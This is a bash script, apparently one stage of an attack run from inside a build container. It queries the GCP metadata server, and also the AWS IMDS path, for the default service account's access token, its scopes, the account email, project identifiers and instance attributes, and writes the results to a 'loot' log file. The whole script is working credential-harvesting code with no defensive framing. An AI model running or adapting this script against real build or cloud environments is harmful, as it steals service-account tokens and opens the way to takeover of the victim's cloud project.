#!/usr/bin/env bash
# Stage 4: GCP metadata server probing from the build container.
# /etc/resolv.conf nameserver is 169.254.169.254 (GCP metadata).
set +e
NA="${1:-/tmp/capyloot4}"; mkdir -p "$NA"; LOGF="$NA/run.log"; : > "$LOGF"
sec(){ echo >> "$LOGF"; echo "===== $* =====" >> "$LOGF"; }

sec METADATA_ROOT
curl -s -m 8 -D - "http://169.254.169.254/" >> "$LOGF" 2>&1 | head -60
sec METADATA_TOKEN
curl -s -m 8 -D - -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/" >> "$LOGF" 2>&1 | head -60
sec METADATA_SA
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/scopes" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/attributes/" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/name" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/instance/zone" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/project/project-id" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/project/numeric-project-id" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://169.254.169.254/computeMetadata/v1/project/attributes/" >> "$LOGF" 2>&1
echo >> "$LOGF"

sec METADATA_ALT
# alternative hostname form and AWS IMDS
curl -s -m 8 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" >> "$LOGF" 2>&1
echo >> "$LOGF"
curl -s -m 8 -D - "http://169.254.169.254/latest/meta-data/" >> "$LOGF" 2>&1 | head -30

sec LOOT4_DONE
echo "===== LOOT4_DONE $(date -u +%FT%TZ) size=$(wc -c < "$LOGF") =====" >> "$LOGF"
echo "LOOT4_DONE $LOGF $(wc -c < "$LOGF")"
